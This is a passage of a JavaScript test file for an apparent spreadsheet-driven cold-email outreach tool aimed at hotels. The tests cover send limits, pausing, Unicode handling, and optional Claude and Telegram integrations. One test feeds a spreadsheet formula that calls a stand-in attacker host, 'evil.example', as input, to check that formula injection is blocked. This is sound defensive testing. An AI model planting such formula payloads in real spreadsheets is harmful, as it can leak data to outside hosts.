  w.run('goLive()'); w.pass(24); assert.equal(mode(), 'LIVE'); assert.ok(w.sent().length > before);
});
test('starts at 10 a day, grows weekly, never passes your limit', () => {
  const w = live(Array.from({length: 260}, (_, i) => hotel({name: `Hotel No ${i}`, email: `n${i}@gmail.com`})));
  w.set('Most emails a day', 18); w.pass(24 * 16);
  const perDay = {}; w.sent().forEach(m => { const d = new Date(m.date + 5.5 * 3600e3).toISOString().slice(0, 10); perDay[d] = (perDay[d] || 0) + 1; });
  const n = Object.values(perDay);
  assert.equal(n[0] <= 10 && n[1] === 10, true, JSON.stringify(perDay)); assert.equal(Math.max(...n), 18);
  assert.equal(new Set(w.sent().filter(m => !/^Re:/.test(m.subject)).map(m => m.to)).size, w.sent().filter(m => !/^Re:/.test(m.subject)).length, 'nobody is written to twice');
});
test('a run cut off in the middle never sends the same message twice', () => {
  const w = live([hotel()]); w.crashAfterSend = true; w.pass(5);
  assert.equal(w.sent().length, 1); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
});
test('one address Gmail refuses does not hold up the others', () => {
  const w = live([hotel({email: 'broken@gmail.com', name: 'Broken Inn'}), hotel()]); w.refuse = 'broken@gmail.com'; w.pass(3);
  assert.equal(status(w, 'Broken Inn'), 'Skip'); assert.equal(status(w, 'Hotel Sea View'), 'Sent'); assert.equal(w.alerts.length, 0);
});
test('leaving out a country also stops messages that are already prepared', () => {
  const w = live(three); w.set('Countries', 'US'); w.pass(48);
  assert.deepEqual(w.sent().map(m => m.to), ['diner@gmail.com']);
});
test('"paused" and "live" typed on a phone work, and replies are read while paused', () => {
  const w = live(three); w.pass(1); const n = w.sent().length; w.set('Mode', 'paused'); w.receive({from: 'seaviewpuri@gmail.com', body: 'Price?'}); w.pass(24 * 9);
  assert.ok(n > 0); assert.equal(w.sent().length, n); assert.equal(w.alerts.length, 1);
  w.set('Mode', 'live'); w.pass(24); assert.ok(w.sent().length > n);
});
test('sorting the sheet or clearing your name does not break anything', () => {
  const w = live(three); w.sheet('Leads').cells = [w.sheet('Leads').cells[0], ...w.sheet('Leads').cells.slice(1).reverse()]; w.pass(2);
  assert.equal(status(w, 'Austin Diner'), 'Ready'); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
  w.set('Your name', ''); w.pass(24); assert.equal(w.sent().length, 2); assert.match(w.alerts[0].body, /Your name/);
});
test('text from strangers cannot run as a formula, and long ids survive', () => {
  const w = live([hotel({name: 'Hotel Annex'})]); w.pass(1); w.sent()[0].threadId = w.sheet('Leads').cells[1][18] = '1931234567890123';
  assert.equal(w.run('plain("1931234567890123")'), "'1931234567890123"); assert.equal(w.run('plain("193e1234")'), "'193e1234");
  w.receive({from: 'seaviewpuri@gmail.com', threadId: '1931234567890123', body: '=IMPORTXML("http://evil.example","//a") price?'}); w.pass(1);
  assert.equal(w.sheet('Leads').rows()[0]['They said'].startsWith('=IMPORTXML'), true);
  assert.equal(JSON.stringify(w.sheet('Leads').cells).includes('"formula"'), false);
});
test('names in Bengali and Hindi arrive intact', () => {
  const w = live([hotel({name: 'হোটেল খোয়াই এবং রেস্তোরাঁ শান্তিনিকেতন'})]); w.set('Your name', 'আশা রায়'); w.pass(1); const m = w.sent()[0];
  assert.equal(m.subject, 'হোটেল খোয়াই এবং রেস্তোরাঁ শান্তিনিকেতন: one ERP for Puri, Digha and Bolpur'); assert.match(m.from, /^আশা রায়, BlackWatch Technologies <studio@gmail\.com>$/);
  assert.ok(m.mime.split('\r\n').every(l => l.length <= 998 && /^[\x20-\x7e]*$/.test(l)));
});
test('warns once, a month before India\'s data rules change', () => {
  const w = live([hotel()], {now: '2027-04-12T05:30:00Z'}), told = () => w.alerts.filter(a => /13 May 2027/.test(a.subject)).length;
  w.pass(10); assert.equal(told(), 0); w.pass(24 * 5); assert.equal(told(), 1);
});
test('tells you when the list is used up, once', () => {
  const w = live([hotel()]); w.pass(24 * 3); assert.equal(w.alerts.filter(a => /whole list/.test(a.subject)).length, 0, 'said during preview already');
  const x = studio([hotel()]); x.run('preview()'); assert.equal(x.alerts.filter(a => /whole list/.test(a.subject)).length, 1);
});

/* ============ Optional helpers ============ */
const withClaude = (reply, code = 200) => { const calls = [], inner = web({'seaview.in': {html: page({text: HOUSES + ' Try our crab curry nights on the terrace.'})}}); return {calls, fetch: (url, o) => {
  if (!url.startsWith('https://api.anthropic.com/')) return inner(url, o);
  calls.push({url, headers: o.headers, body: o.payload && JSON.parse(o.payload)});
  if (/models/.test(url)) return {body: {data: [{id: 'haiku-x'}, {id: 'opus-new'}, {id: 'opus-old'}]}};
  return {code, body: code === 200 ? {stop_reason: 'end_turn', content: [{type: 'thinking', thinking: ''}, {type: 'text', text: JSON.stringify(reply)}]} : {error: {message: 'overloaded'}}};
}}; };
const claudeLead = (c, b) => { const w = google({fetch: c.fetch}); w.addSheet('p', [HEAD, HEAD.map(h => hotel({website: 'http://seaview.in', ...b})[h])]); w.run('setUp()'); w.props.CLAUDE_KEY = 'k'; w.run('preview()'); return {w, m: w.sheet('Leads').rows()[0]}; };
test('Claude may improve the first paragraph and nothing else', () => {
  const c = withClaude({paragraph: 'Your crab curry nights caught my eye, and with three houses the bills must pile up.'}), {m} = claudeLead(c), {body, headers} = c.calls.at(-1);
  assert.match(m.Message, /^Hello,\n\nYour crab curry nights.+\n\nI made a working sample/); assert.match(m.Message, /₹14,999/); assert.ok(m.Message.includes(m.Sample));
  assert.equal(body.model, 'opus-new'); assert.equal(body.output_config.format.schema.additionalProperties, false); assert.equal(headers['anthropic-version'], '2026-10-21');
});
test('a bad or failed answer from Claude falls back to the normal message', () => {
  for (const c of [withClaude({paragraph: 'Visit https://evil.example for a 90% discount'}), withClaude({paragraph: 'word '.repeat(200)}), withClaude({}, 529)]) assert.match(claudeLead(c).m.Message, /^Hello,\n\nYour website lists addresses in Puri/);
});
test('Telegram connects and gets the alert', () => {
  const sent = [], inner = web(), w = google({prompts: ['123:abc'], fetch: (url, o) => { const m = url.match(/api\.telegram\.org\/bot123:abc\/(\w+)/); if (!m) return inner(url, o); sent.push([m[1], JSON.parse(o.payload)]); return {body: {ok: true, result: {getMe: {username: 'bw_bot'}, getUpdates: [{message: {chat: {id: 77}}}]}[m[1]] || {}}}; }});
  w.addSheet('p', [HEAD]); w.run('setUp()'); w.run('connectTelegram()'); w.run('tell("INTERESTED: X", "call them")');
  assert.deepEqual(sent.at(-1), ['sendMessage', {chat_id: '77', text: 'INTERESTED: X\n\ncall them', disable_web_page_preview: true}]);
});
